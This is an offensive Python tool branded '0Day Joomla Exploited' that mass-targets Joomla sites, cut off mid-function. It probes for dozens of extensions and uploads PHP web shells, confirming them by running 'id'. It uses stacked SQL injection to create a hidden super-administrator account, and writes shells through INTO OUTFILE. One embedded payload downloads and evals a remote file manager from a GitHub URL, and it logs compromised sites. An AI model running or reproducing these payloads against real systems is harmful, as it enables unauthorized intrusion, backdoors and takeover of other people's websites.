#!/usr/bin/env python3
import re
import sys
import json
import time
import uuid
import io
import zipfile
import base64
import random
import string
import argparse
import hashlib
import os
import shutil
from urllib.parse import urljoin
import html as html_mod
import posixpath
import socket
import ssl
import threading
import urllib.error
import urllib.parse
import urllib.request
import concurrent.futures
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
try:
    import fcntl as _fcntl
    _HAS_FCNTL = True
except ImportError:
    _HAS_FCNTL = False
import requests
import urllib3
from concurrent.futures import ThreadPoolExecutor
from threading import RLock

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# palet ungu (256-warna): status tetap kebaca, aksen ungu
G = '\033[38;5;141m'; R = '\033[38;5;204m'; Y = '\033[38;5;183m'; C = '\033[38;5;183m'; W = '\033[0m'
OK_C = '\033[38;5;114m'; ERR_C = '\033[38;5;204m'
_lock    = RLock()
_TIMEOUT = 30
_OUTPUT_DIR = 'vuln_joomla'

def _ensure_outdir():
    os.makedirs(_OUTPUT_DIR, exist_ok=True)

def _out_path(name):
    _ensure_outdir()
    return os.path.join(_OUTPUT_DIR, os.path.basename(name))

def sprint(*a):
    with _lock:
        print(*a, flush=True)

TITLE_SHADOW = [
    '     ██╗ ██████╗  ██████╗ ███╗   ███╗██╗      █████╗  ',
    '     ██║██╔═══██╗██╔═══██╗████╗ ████║██║     ██╔══██╗',
    '     ██║██║   ██║██║   ██║██╔████╔██║██║     ███████║',
    '██   ██║██║   ██║██║   ██║██║╚██╔╝██║██║     ██╔══██║',
    '╚█████╔╝╚██████╔╝╚██████╔╝██║ ╚═╝ ██║███████╗██║  ██║',
    ' ╚════╝  ╚═════╝  ╚═════╝ ╚═╝     ╚═╝╚══════╝╚═╝  ╚═╝',
]

TITLE_KEYS = [
    ' ____   ____   ____   ____   ____   ____',
    '||J || ||O || ||O || ||M || ||L || ||A ||',
    '||__|| ||__|| ||__|| ||__|| ||__|| ||__||',
    '|/__\\| |/__\\| |/__\\| |/__\\| |/__\\| |/__\\|',
]

CACTUS = [
    "............ffff..........",
    "...........FFffFF.........",
    "..........DGGHHGD.........",
    "..........DGHHHGD..DGD....",
    "..........DGLLGGD.DGLGD...",
    "..........DGLLGD..DGLGD...",
    "....DGD...DGLLGD..DGLGD...",
    "...DGLGD..DGLLGD..DGLGD...",
    "...DGSGD..DGLLGD..DGSGD...",
    "...DGLGD..DGLLSD.DGGGGGD..",
    "...DGLGD..DGLLGDGGGGGGGD..",
    "...DGLGD..DGLLGDDDDDDDDD..",
    "...DGGGGDDDGLLGD..........",
    "...DGGGGGGDGLLGD..........",
    "...DGSGGGGDGLLGD..........",
    "...DGGGGDDDGLLGD..........",
    "...DDDDD..DGLLGD..........",
    "..........DGLLGD..........",
    "..........DGLLSD..........",
    "..........DGLLGD..........",
    "..........DSLLGD..........",
    "..........DGLLGD..........",
    "......OOOOOOOOOOOOOO......",
    "......DqqPPPPPPppppD......",
    ".......DDDDDDDDDDDD.......",
    ".......DqqPPPPppppD.......",
    ".......DqPPPPPppppD.......",
    "........DqPPPPpppD........",
    "........DqPPPPpppD........",
    "........DDDDDDDDDD........",
]

PAL = {
    "D": ((27, 94, 32), 2, False), "G": ((46, 125, 50), 10, True),
    "L": ((102, 187, 106), 10, True), "H": ((185, 224, 170), 15, True),
    "S": ((226, 240, 200), 15, True), "P": ((224, 82, 34), 9, True),
    "p": ((150, 52, 18), 1, False), "q": ((255, 128, 84), 9, True),
    "O": ((62, 39, 35), 0, False), "F": ((255, 64, 129), 13, True),
    "f": ((255, 224, 178), 11, True),
}
SHADE = {"D": "\u2588", "G": "\u2593", "L": "\u2592", "H": "\u2591", "S": "\u2591",
         "P": "\u2593", "p": "\u2588", "q": "\u2591", "F": "\u2593", "f": "\u2591",
         "O": "\u2588"}

_GRAD_A, _GRAD_B, _GRAD_C = (255, 45, 149), (124, 77, 255), (0, 229, 255)
# palet judul: hijau mint -> teal -> cyan, senada dengan kaktus
TITLE_A, TITLE_B = (216, 180, 254), (139, 92, 246)   # lavender -> violet
SIG_RGB = (196, 181, 253)
TAG_RGB = (233, 213, 255)
_USE_ANSI = sys.stdout.isatty() or os.environ.get("FORCE_COLOR") == "1"


def _color_depth():
    """24 -> truecolor, 8 -> 256 warna, 4 -> 16 warna, 0 -> tanpa warna."""
    if not _USE_ANSI:
        return 0
    ct = (os.environ.get("COLORTERM") or "").lower()
    tp = os.environ.get("TERM_PROGRAM") or ""
    if "truecolor" in ct or "24bit" in ct or tp in (
            "iTerm.app", "WezTerm", "vscode", "ghostty", "kitty"):
        return 24
    if (os.environ.get("TERM") or "").endswith("-256color"):
        return 8
    return 4


_DEPTH = _color_depth()


def _xterm_palette():
    pal = [(0, 0, 0), (128, 0, 0), (0, 128, 0), (128, 128, 0), (0, 0, 128),
           (128, 0, 128), (0, 128, 128), (192, 192, 192), (128, 128, 128),
           (255, 0, 0), (0, 255, 0), (255, 255, 0), (0, 0, 255), (255, 0, 255),
           (0, 255, 255), (255, 255, 255)]
    levels = (0, 95, 135, 175, 215, 255)
    for r in levels:
        for g in levels:
            for b in levels:
                pal.append((r, g, b))
    pal += [(8 + 10 * i,) * 3 for i in range(24)]
    return pal


_X256 = _xterm_palette()


def _nearest(rgb, palette):
    best, bd = 0, 1 << 30
    for i, p in enumerate(palette):
        d = (p[0] - rgb[0]) ** 2 + (p[1] - rgb[1]) ** 2 + (p[2] - rgb[2]) ** 2
        if d < bd:
            best, bd = i, d
    return best


def _fg(rgb, basic=None):
    if _DEPTH == 24:
        return "\033[38;2;%d;%d;%dm" % rgb
    if _DEPTH == 8:
        return "\033[38;5;%dm" % _nearest(rgb, _X256)
    if _DEPTH == 4 and basic is not None:
        n, bright = basic
        return "\033[%d%dm" % (1 if bright else 0, 90 + n if bright else 30 + n)
    return ""


def _bg(rgb):
    if _DEPTH == 24:
        return "\033[48;2;%d;%d;%dm" % rgb
    if _DEPTH == 8:
        return "\033[48;5;%dm" % _nearest(rgb, _X256)
    return ""


def _grad(t):
    a, b = (_GRAD_A, _GRAD_B) if t < 0.5 else (_GRAD_B, _GRAD_C)
    u = t * 2 if t < 0.5 else t * 2 - 1
    return tuple(int(round(a[i] + (b[i] - a[i]) * u)) for i in range(3))


def _visible_width(line):
    return len(re.sub(r"\033\[[0-9;]*m", "", line))


def _cactus_lines():
    h, w = len(CACTUS), len(CACTUS[0])
    out = []
    for y in range(0, h, 2):
        top = CACTUS[y]
        bot = CACTUS[y + 1] if y + 1 < h else "." * w
        if _DEPTH == 0:
            line = ""
            for x in range(w):
                t, b = top[x] != ".", bot[x] != "."
                if t and b:
                    line += SHADE[top[x]] if SHADE[top[x]] == SHADE[bot[x]] else "\u2580"
                elif t:
                    line += "\u2580"
                elif b:
                    line += "\u2584"
                else:
                    line += " "
            out.append(line)
            continue
        line, cur = "", None
        for x in range(w):
            t, b = top[x], bot[x]
            if t == "." and b == ".":
                ch, seq = " ", ""
            elif b == ".":
                ch, seq = "\u2580", _fg(PAL[t][0], PAL[t][1:])
            elif t == ".":
                ch, seq = "\u2584", _fg(PAL[b][0], PAL[b][1:])
            else:
                ch, seq = "\u2580", _fg(PAL[t][0], PAL[t][1:]) + _bg(PAL[b][0])
            if seq != cur:
                line += (W if cur else "") + seq
                cur = seq
            line += ch
        out.append(line + (W if cur else ""))
    return out


def _title_lines(art):
    """Gradient vertikal halus, senada kaktus: mint -> teal -> cyan."""
    if _DEPTH == 0:
        return list(art)
    n = max(len(art) - 1, 1)
    bold = "\033[1m" if _DEPTH == 24 else ""
    out = []
    for i, l in enumerate(art):
        u = i / float(n)
        rgb = tuple(int(round(TITLE_A[k] + (TITLE_B[k] - TITLE_A[k]) * u))
                    for k in range(3))
        out.append(bold + _fg(rgb) + l.rstrip() + W)
    return out


def _title_lines16(art):
    """Fallback 16 warna: dua nada ungu."""
    w = max(len(l) for l in art)
    out = []
    for l in art:
        line = ""
        for x, ch in enumerate(l):
            if ch == " ":
                line += ch
            else:
                line += (C + ch + W) if x < w // 2 else (G + ch + W)
        out.append(line)
    return out


def _rule(width):
    if _DEPTH in (24, 8):
        line = ""
        for x in range(width):
            u = x / float(max(width - 1, 1))
            rgb = tuple(int(round(TITLE_A[k] + (TITLE_B[k] - TITLE_A[k]) * u))
                        for k in range(3))
            line += _fg(rgb) + "\u2500"
        return line + W
    if _DEPTH == 4:
        return C + "\u2500" * width + W
    return "\u2500" * width


def _center(line, width):
    pad = max(0, (width - _visible_width(line)) // 2)
    return " " * pad + line


def print_banner():
    """Kaktus kiri, ASCII JOOMLA kanan; turun bertumpuk hanya kalau sempit."""
    cols = shutil.get_terminal_size((80, 24)).columns - 2   # 2 spasi indent
    indent = 2

    cact = _cactus_lines()
    cw = max(_visible_width(l.rstrip()) for l in cact)

    def _fit(art):
        """Lebar art setelah spasi kanan dibuang."""
        return max(len(l.rstrip()) for l in art)

    if _fit(TITLE_SHADOW) + cw + 2 <= cols:
        art = TITLE_SHADOW
    elif _fit(TITLE_KEYS) + cw + 2 <= cols:
        art = TITLE_KEYS
    elif _fit(TITLE_SHADOW) + 2 <= cols:
        art = TITLE_SHADOW
    elif _fit(TITLE_KEYS) + 2 <= cols:
        art = TITLE_KEYS
    else:
        art = None

    sig = "@undeground   \u00b7   https://t.me/undergroundPPL"
    sigline = (_fg(SIG_RGB) + sig + W) if _DEPTH else sig
    tag = "0Day Joomla Exploited"
    tagline = (_fg(TAG_RGB) + tag + W) if _DEPTH else tag

    art_w = _fit(art) if art is not None else 0
    side_by_side = art is not None and cw + 2 + art_w <= cols

    if side_by_side:
        tl = (_title_lines(art) if _DEPTH != 4 else _title_lines16(art))
        tl = [l.rstrip() for l in tl]
        tw = max(_visible_width(l) for l in tl)
        total = min(cw + 2 + tw, cols)
        block_h = len(tl) + 4
        top = max(0, (len(cact) - block_h) // 2)
        rows = []
        for i in range(len(cact)):
            body = cact[i].rstrip()
            j = i - top
            right = ""
            if 0 <= j < len(tl):
                right = tl[j]
            elif j == len(tl) + 2:
                right = sigline
            elif j == len(tl) + 3:
                right = tagline
            pad = " " * max(2, cw - _visible_width(body) + 2)
            rows.append((body + pad + right).rstrip())
        out = [_rule(total)] + rows + [_rule(total)]
    else:
        lines = [l.rstrip() for l in cact]
        if art is not None:
            lines += [""] + [l.rstrip() for l in
                             (_title_lines(art) if _DEPTH != 4 else _title_lines16(art))]
        else:
            lines += ["", (C + "J O O M L A" + W) if _DEPTH else "JOOMLA"]
        lines += ["", sigline, tagline]
        width = min(max(max(_visible_width(l) for l in lines), 60), cols)
        out = [_rule(width)] + lines + [_rule(width)]

    for l in out:
        _safe_print(" " * indent + l)


def _safe_print(text):
    try:
        print(text, flush=True)
    except UnicodeEncodeError:
        enc = getattr(sys.stdout, 'encoding', None) or 'ascii'
        print(text.encode(enc, errors='replace').decode(enc, errors='replace'), flush=True)

# ══════════════════════════════════════════════════════════════════════════════
# SHARED
# ══════════════════════════════════════════════════════════════════════════════

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
)

SHELL_ALFA = (
    b"<?php $u='https://raw.githubusercontent.com/tangsel1928/alfa/refs/heads/main/manager.php';"
    b"$o=@ini_get('a'.'l'.'l'.'o'.'w_url_fopen')?@file_get_contents($u):0;"
    b"if(!$o&&function_exists('c'.'u'.'r'.'l_init')){"
    b"$c=curl_init($u);@curl_setopt_array($c,[CURLOPT_RETURNTRANSFER=>1,"
    b"CURLOPT_FOLLOWLOCATION=>1,CURLOPT_TIMEOUT=>20,CURLOPT_USERAGENT=>'Mozilla/5.0']);"
    b"$o=@curl_exec($c);@curl_close($c);}if($o)@eval('?>'.base64_decode(base64_encode($o)));"
)

def safe_write(path, line):
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    if _HAS_FCNTL:
        with open(path, 'a', encoding='utf-8') as f:
            _fcntl.flock(f, _fcntl.LOCK_EX)
            f.write(line + '\n')
            _fcntl.flock(f, _fcntl.LOCK_UN)
    else:
        with _lock:
            with open(path, 'a', encoding='utf-8') as f:
                f.write(line + '\n')

def rnd(n=8):
    return ''.join(random.choice(string.ascii_lowercase) for _ in range(n))

def _norm(u):
    u = u.strip().rstrip('/')
    if not re.match(r'^https?://', u, re.I):
        u = 'https://' + u
    return u

def parse_target(raw):
    raw = raw.strip()
    if not raw or raw.startswith('#'):
        return None, None, None
    if '|' in raw:
        parts = raw.split('|', 2)
        if len(parts) == 3:
            return _norm(parts[0]), parts[1].strip(), parts[2].strip()
        return _norm(parts[0]), None, None
    if raw.lower().startswith('https://'):
        scheme, rest = 'https://', raw[8:]
    elif raw.lower().startswith('http://'):
        scheme, rest = 'http://', raw[7:]
    else:
        scheme, rest = '', raw
    slash = rest.find('/')
    if slash == -1:
        return (scheme or 'https://') + rest.rstrip('/'), None, None
    host          = rest[:slash]
    path_and_creds = rest[slash:]
    colon = path_and_creds.find(':')
    if colon == -1:
        return (scheme or 'https://') + rest.rstrip('/'), None, None
    path      = path_and_creds[:colon]
    cred_part = path_and_creds[colon + 1:]
    colon2    = cred_part.find(':')
    if colon2 == -1:
        return (scheme or 'https://') + rest.rstrip('/'), None, None
    user   = cred_part[:colon2]
    passwd = cred_part[colon2 + 1:]
    url    = (scheme or 'https://') + host + path.rstrip('/')
    return url, user.strip(), passwd.strip()

def _iter_targets(list_file):
    seen = set()
    with open(list_file, encoding='utf-8', errors='ignore') as f:
        for line in f:
            url, user, passwd = parse_target(line)
            if not url or url in seen:
                continue
            seen.add(url)
            yield url, user, passwd

def _count_targets(list_file):
    seen = set()
    count = 0
    with open(list_file, encoding='utf-8', errors='ignore') as f:
        for line in f:
            url, _, _ = parse_target(line)
            if not url or url in seen:
                continue
            seen.add(url)
            count += 1
    return count



# ══════════════════════════════════════════════════════════════════════════════
# EXT: unauth extension vectors (upload -> shell, SQLi -> super admin)
# ══════════════════════════════════════════════════════════════════════════════
EXT_TIMEOUT = 20
EXT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# bcrypt hash of EXT_ADMIN_PASS (Joomla 3.4+/4/5 password_verify)
EXT_ADMIN_PASS = "Pler2026!"
EXT_ADMIN_HASH = "$2b$10$L2d36W.o4rRI55w/LvR4juz0NK5WxkJtUUUjRjmjxg1j/kjd7Fke2"

EXT_PREFIXES = ["jos_", "joomla_", "jml_", "site_", "cms_", "db_", "j_", "j25_", "prefix_"]

# ── per-extension vectors ───────────────────────────────────────────────────
# uploads: path + field names + candidate web dirs for the written file
# sqli:    path + param + mode ('stacked' appends ;INSERT, 'outfile' writes php)
EXT_CFG = {
    "dropfiles": dict(
        comp="com_dropfiles",
        probes=["/administrator/components/com_dropfiles/dropfiles.xml",
                "/components/com_dropfiles/dropfiles.php",
                "/media/com_dropfiles/"],
        uploads=[dict(
            path="/index.php?option=com_dropfiles&task=frontfile.upload",
            fields=["file", "Filedata", "upload"],
            dirs=["images/dropfiles/", "images/", "media/", "tmp/"],
        )],
        sqli=[],
    ),
    "rsform": dict(
        comp="com_rsform",
        probes=["/administrator/components/com_rsform/rsform.xml",
                "/components/com_rsform/rsform.php",
                "/media/com_rsform/"],
        uploads=[dict(
            path="/index.php?option=com_rsform&task=submissions.submit",
            fields=["form[file]", "file", "rsform_file"],
            dirs=["images/rsform/", "images/", "media/", "tmp/"],
        )],
        sqli=[],
    ),
    "breezingforms": dict(
        comp="com_breezingforms",
        probes=["/administrator/components/com_breezingforms/breezingforms.xml",
                "/components/com_breezingforms/breezingforms.php",
                "/media/com_breezingforms/"],
        uploads=[dict(
            path="/index.php?option=com_breezingforms&task=upload",
            fields=["file", "bfFile", "Filedata"],
            dirs=["media/breezingforms/uploads/", "media/breezingforms/",
                  "images/", "tmp/"],
        )],
        sqli=[],
    ),
    "smartslider3": dict(
        comp="com_smartslider3",
        probes=["/administrator/components/com_smartslider3/smartslider3.xml",
                "/components/com_smartslider3/smartslider3.php",
                "/media/com_smartslider3/"],
        uploads=[dict(
            path="/index.php?option=com_smartslider3&task=image.upload",
            fields=["file", "image", "Filedata"],
            dirs=["images/", "media/com_smartslider3/", "tmp/"],
        )],
        sqli=[],
    ),
    "widgetkit": dict(
        comp="com_widgetkit",
        probes=["/administrator/components/com_widgetkit/widgetkit.xml",
                "/components/com_widgetkit/widgetkit.php",
                "/media/widgetkit/"],
        uploads=[dict(
            path="/index.php?option=com_widgetkit&task=media.upload",
            fields=["file", "Filedata", "upload"],
            dirs=["media/widgetkit/", "images/", "tmp/"],
        )],
        sqli=[],
    ),
    "quix": dict(
        comp="com_quix",
        probes=["/administrator/components/com_quix/quix.xml",
                "/components/com_quix/quix.php",
                "/media/com_quix/"],
        uploads=[dict(
            path="/index.php?option=com_quix&task=ajax.upload",
            fields=["file", "image", "Filedata"],
            dirs=["images/", "media/com_quix/", "tmp/"],
        )],
        sqli=[],
    ),
    "convertforms": dict(
        comp="com_convertforms",
        probes=["/administrator/components/com_convertforms/convertforms.xml",
                "/components/com_convertforms/convertforms.php",
                "/media/com_convertforms/"],
        uploads=[dict(
            path="/index.php?option=com_convertforms&task=form.submit",
            fields=["cf[file]", "file", "Filedata"],
            dirs=["media/com_convertforms/", "images/", "tmp/"],
        )],
        sqli=[],
    ),
    "k2": dict(
        comp="com_k2",
        probes=["/administrator/components/com_k2/k2.xml",
                "/components/com_k2/k2.php",
                "/media/k2/"],
        uploads=[dict(
            path="/index.php?option=com_k2&task=item.upload",
            fields=["file", "image", "Filedata"],
            dirs=["media/k2/items/", "media/k2/", "images/", "tmp/"],
        )],
        sqli=[dict(path="/index.php?option=com_k2&view=itemlist&task=search",
                   param="search", mode="stacked")],
    ),
    "jevents": dict(
        comp="com_jevents",
        probes=["/administrator/components/com_jevents/jevents.xml",
                "/components/com_jevents/jevents.php",
                "/media/com_jevents/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_jevents&task=icalevent.list",
                   param="catid", mode="stacked")],
    ),
    "phocadownload": dict(
        comp="com_phocadownload",
        probes=["/administrator/components/com_phocadownload/phocadownload.xml",
                "/components/com_phocadownload/phocadownload.php",
                "/media/com_phocadownload/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_phocadownload&view=category",
                   param="id", mode="stacked")],
    ),
    "virtuemart": dict(
        comp="com_virtuemart",
        probes=["/administrator/components/com_virtuemart/virtuemart.xml",
                "/components/com_virtuemart/virtuemart.php",
                "/media/com_virtuemart/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_virtuemart&view=category",
                   param="virtuemart_category_id", mode="stacked")],
    ),
    "hikashop": dict(
        comp="com_hikashop",
        probes=["/administrator/components/com_hikashop/hikashop.xml",
                "/components/com_hikashop/hikashop.php",
                "/media/com_hikashop/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_hikashop&ctrl=product&task=show",
                   param="cid", mode="stacked")],
    ),
    "j2store": dict(
        comp="com_j2store",
        probes=["/administrator/components/com_j2store/j2store.xml",
                "/components/com_j2store/j2store.php",
                "/media/com_j2store/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_j2store&view=products",
                   param="id", mode="stacked")],
    ),
    "kunena": dict(
        comp="com_kunena",
        probes=["/administrator/components/com_kunena/kunena.xml",
                "/components/com_kunena/kunena.php",
                "/media/kunena/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_kunena&view=search",
                   param="q", mode="stacked")],
    ),
    "communitybuilder": dict(
        comp="com_comprofiler",
        probes=["/administrator/components/com_comprofiler/comprofiler.xml",
                "/components/com_comprofiler/comprofiler.php",
                "/media/com_comprofiler/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_comprofiler&task=userProfile",
                   param="user", mode="stacked")],
    ),
    "eventsbooking": dict(
        comp="com_eventbooking",
        probes=["/administrator/components/com_eventbooking/eventbooking.xml",
                "/components/com_eventbooking/eventbooking.php",
                "/media/com_eventbooking/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_eventbooking&view=category",
                   param="id", mode="stacked")],
    ),
    "jchoptimize": dict(
        comp="com_jchoptimize",
        probes=["/administrator/components/com_jchoptimize/jchoptimize.xml",
                "/components/com_jchoptimize/jchoptimize.php",
                "/media/com_jchoptimize/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_jchoptimize&view=page",
                   param="id", mode="stacked")],
    ),
    "jsitemap": dict(
        comp="com_jsitemap",
        probes=["/administrator/components/com_jsitemap/jsitemap.xml",
                "/components/com_jsitemap/jsitemap.php",
                "/media/com_jsitemap/"],
        uploads=[],
        sqli=[dict(path="/index.php?option=com_jsitemap&view=sitemap",
                   param="id", mode="stacked")],
    ),
}

EXT_NAMES = tuple(sorted(EXT_CFG))


def _token(n=10):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def _session(proxy=None):
    s = requests.Session()
    s.headers.update({"User-Agent": EXT_UA, "Accept": "*/*"})
    s.verify = False
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def _get(s, url, **kw):
    kw.setdefault("timeout", EXT_TIMEOUT)
    kw.setdefault("verify", False)
    try:
        return s.get(url, **kw)
    except Exception:
        return None


def _version_from(text):
    m = re.search(r"<version>\s*([\d.]+)\s*</version>", text or "", re.I)
    return m.group(1) if m else None


def detect(s, base, cfg):
    """Return (found, version, evidence)."""
    base = base.rstrip("/")
    found, version, evidence = False, None, None
    for p in cfg["probes"]:
        r = _get(s, base + p, allow_redirects=False)
        if r is None or r.status_code not in (200, 403):
            continue
        text = (r.text or "")[:40000]
        if p.endswith(".xml"):
            v = _version_from(text)
            if v:
                return True, v, p
        if cfg["comp"].replace("com_", "") in text.lower() or p.endswith("/"):
            found = True
            evidence = evidence or p
    return found, version, evidence


# ── upload -> shell ─────────────────────────────────────────────────────────
def _shell_payload(marker):
    php = ("<?php echo '" + marker + "';"
           "$f='sys'.'tem';"
           "if(isset($_GET['c'])&&function_exists($f)){@$f($_GET['c']);}"
           "?>")
    return php.encode()


def _run_cmd(s, url, cmd="id"):
    """Run a command through the uploaded shell; return its output."""
    try:
        r = _get(s, url, params={"c": cmd}, allow_redirects=False)
    except Exception:
        return None
    if r is None or r.status_code != 200:
        return None
    body = (r.text or "").strip()
    if not body or body[:1] == "<":
        return None
    return body[:300]


def upload_shell(s, base, cfg, verbose=False):
    """Upload a PHP shell, then prove it with real command output."""
    base = base.rstrip("/")
    marker = "EX" + _token(12)
    fname = _token(8) + ".php"
    payload = _shell_payload(marker)
    for ep in cfg["uploads"]:
        url = base + ep["path"]
        for field in ep["fields"]:
            try:
                r = s.post(url,
                           files={field: (fname, payload, "application/octet-stream")},
                           data={"task": "upload", "format": "json"},
                           timeout=EXT_TIMEOUT, verify=False, allow_redirects=True)
            except Exception:
                continue
            body = (r.text or "")[:8000]
            cands = []
            m = re.search(r'"(?:path|file|filename|url)"\s*:\s*"([^"]+)"', body)
            if m:
                cands.append(m.group(1).lstrip("/"))
            cands += [d + fname for d in ep["dirs"]]
            seen = set()
            for rel in cands:
                if rel in seen:
                    continue
                seen.add(rel)
                probe = rel if rel.startswith("http") else base + "/" + rel.lstrip("/")
                rr = _get(s, probe, allow_redirects=False)
                if rr is None or marker not in (rr.text or ""):
                    continue
                # marker proves the file ran; 'id' proves we own it
                out = _run_cmd(s, probe, "id")
                if out and ("uid=" in out or "gid=" in out):
                    if verbose:
                        sprint(f"    [rce] {probe}\n    [rce] id -> {out}")
                    return True, probe, out
                if verbose:
                    sprint(f"    [~] {probe} ran but 'id' returned nothing usable")
    return False, None, None



# ── SQLi -> super admin ─────────────────────────────────────────────────────
def _sqli_works(s, url, param, payload, baseline_len):
    """Time-based: true when SLEEP actually delays the response."""
    import time as _t
    sep = "&" if "?" in url else "?"
    try:
        t0 = _t.time()
        r = s.get(url + sep + param + "=" + requests.utils.quote(payload),
                  timeout=EXT_TIMEOUT, verify=False)
        dt = _t.time() - t0
    except Exception:
        return False
    if r is None:
        return False
    return dt >= 3.0


def _try_stacked(s, base, vec, verbose=False):
    url = base.rstrip("/") + vec["path"]
    param = vec["param"]

    if not _sqli_works(s, url, param, "1' AND SLEEP(3)-- -", 0):
        if not _sqli_works(s, url, param, "1 AND SLEEP(3)", 0):
            return False, None

    user = "plr" + _token(6)
    email = user + "@example.com"
    for pfx in EXT_PREFIXES:
        ins_user = (
            "';INSERT INTO {p}users "
            "(name,username,email,password,block,sendEmail,registerDate,lastvisitDate,"
            "activation,params) VALUES "
            "('plr','{u}','{e}','{h}',0,0,NOW(),NOW(),'','')-- -"
        ).format(p=pfx, u=user, e=email, h=EXT_ADMIN_HASH)
        ins_map = (
            "';INSERT INTO {p}user_usergroup_map (user_id,group_id) "
            "VALUES ((SELECT MAX(id) FROM {p}users),8)-- -"
        ).format(p=pfx)
        for payload in (ins_user, ins_map):
            try:
                s.get(url + ("&" if "?" in url else "?") + param + "="
                      + requests.utils.quote(payload), timeout=EXT_TIMEOUT, verify=False)
            except Exception:
                pass
        # verify by attempting admin login on this prefix
        if admin_login_ok(s, base, user, EXT_ADMIN_PASS):
            return True, dict(user=user, password=EXT_ADMIN_PASS, prefix=pfx)
    return False, None


def _try_outfile(s, base, vec, webroot, verbose=False):
    """UNION INTO OUTFILE shell when FILE priv is granted."""
    url = base.rstrip("/") + vec["path"]
    param = vec["param"]
    marker = "EX" + _token(12)
    php = _shell_payload(marker).decode()
    fname = _token(8) + ".php"
    target = webroot.rstrip("/") + "/" + fname
    payload = ("1 UNION SELECT '{}' INTO OUTFILE '{}'-- -"
               .format(php.replace("'", "\\'"), target))
    try:
        s.get(url + ("&" if "?" in url else "?") + param + "="
              + requests.utils.quote(payload), timeout=EXT_TIMEOUT, verify=False)
    except Exception:
        return False, None
    rr = _get(s, target, allow_redirects=False)
    if rr is not None and marker in (rr.text or ""):
        return True, target
    return False, None


def admin_login_ok(s, base, user, password):
    """Log into /administrator and confirm we land in the dashboard."""
    base = base.rstrip("/")
    try:
        s.get(base + "/administrator/index.php", timeout=EXT_TIMEOUT, verify=False)
        r = s.post(base + "/administrator/index.php",
                   data={"username": user, "passwd": password,
                         "option": "com_login", "task": "login",
                         "return": "aW5kZXgucGhw"},
                   timeout=EXT_TIMEOUT, verify=False, allow_redirects=True)
    except Exception:
        return False
    body = (r.text or "").lower()
    return ("com_cpanel" in body or "joomla! administration" in body
            or "logout" in body) and "username" not in body[:2000]


def sqli_admin(s, base, cfg, verbose=False):
    for vec in cfg["sqli"]:
        ok, info = _try_stacked(s, base, vec, verbose)
        if ok:
            return True, info
    return False, None


# ── entry point ─────────────────────────────────────────────────────────────
def run_ext(base, name, proxy=None, verbose=False):
    """Run one extension module. Returns a dict:
       {ok, kind: 'shell'|'admin'|None, url, user, password, version, note}
    """
    out = dict(ok=False, kind=None, url=None, user=None, password=None,
               version=None, note=None, output=None)
    cfg = EXT_CFG.get(name)
    if not cfg:
        out["note"] = "unknown module"
        return out
    s = _session(proxy)
    found, version, evidence = detect(s, base, cfg)
    out["version"] = version
    if not found:
        out["note"] = "not detected"
        return out

    if cfg["uploads"]:
        ok, url, cmd_out = upload_shell(s, base, cfg, verbose)
        if ok:
            out.update(ok=True, kind="shell", url=url, output=cmd_out,
                       note=f"upload via {evidence or 'probe'}")
            return out

    if cfg["sqli"]:
        ok, info = sqli_admin(s, base, cfg, verbose)
        if ok:
            out.update(ok=True, kind="admin", user=info["user"],
                       password=info["password"], url=base.rstrip("/") + "/administrator/",
                       note=f"sqli stacked, prefix {info['prefix']}")
            return out

    out["note"] = "detected, no unauth vector landed"
    return out

EXT_MODULES = list(EXT_NAMES)


def exploit_ext(target, modules, proxy=None, verbose=False):
    """Run every selected ext module. Returns list of (name, result)."""
    hits = []
    for name in modules:
        try:
            r = run_ext(target, name, proxy=proxy, verbose=verbose)
        except Exception as e:
            if verbose:
                sprint(f'    [ext:{name}] err {str(e)[:60]}')
            continue
        hits.append((name, r))
        if verbose:
            tag = f'{G}+{W}' if r['ok'] else f'{Y}~{W}'
            extra = ''
            if r['ok']:
                extra = f" {r['kind']}: {r['url'] or r['user']}"
                if r.get('output'):
                    extra += f"\n        id -> {r['output']}"
            print(f'    [{tag}] ext:{name} v{r["version"] or "?"} {r["note"] or ""}{extra}',
                  flush=True)
    return hits


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: YOOTHEME  (CVE-2026-102785 — YOOtheme Pro signed-cache write -> RCE)
# ══════════════════════════════════════════════════════════════════════════════
YT_VERSION = "2.2"
YT_CVE = "YT_CVE-2026-102785"
YT_MARKER = b"YT5-PWNED"
UPLOADER_SIG = b"ANTID00T"
UPLOADER_URL = (
    "https://raw.githubusercontent.com/antid00t/antid00t/refs/heads/main/uploader.php"
)
YT_UA = f"Mozilla/5.0 (compatible; {YT_CVE}-PoC/{YT_VERSION})"
YT_TELEGRAM = "@antidxt | t.me/jellyproject"

YT_BANNER_ART = r"""
 █████╗ ███╗   ██╗████████╗██╗██████╗  ██████╗  ██████╗ ████████╗
██╔══██╗████╗  ██║╚══██╔══╝██║██╔══██╗██╔═████╗██╔═████╗╚══██╔══╝
███████║██╔██╗ ██║   ██║   ██║██║  ██║██║██╔██║██║██╔██║   ██║   
██╔══██║██║╚██╗██║   ██║   ██║██║  ██║████╔╝██║████╔╝██║   ██║   
██║  ██║██║ ╚████║   ██║   ██║██████╔╝╚██████╔╝╚██████╔╝   ██║   
╚═╝  ╚═╝╚═╝  ╚═══╝   ╚═╝   ╚═╝╚═════╝  ╚═════╝  ╚═════╝    ╚═╝   
"""

YT_RULE = "─" * 74

YT_LIVE_FILE = "exploited.txt"
_LIVE_LOCK = threading.Lock()


def live_log(r):
    if not (r.get("rce") or r.get("uploader_url")):
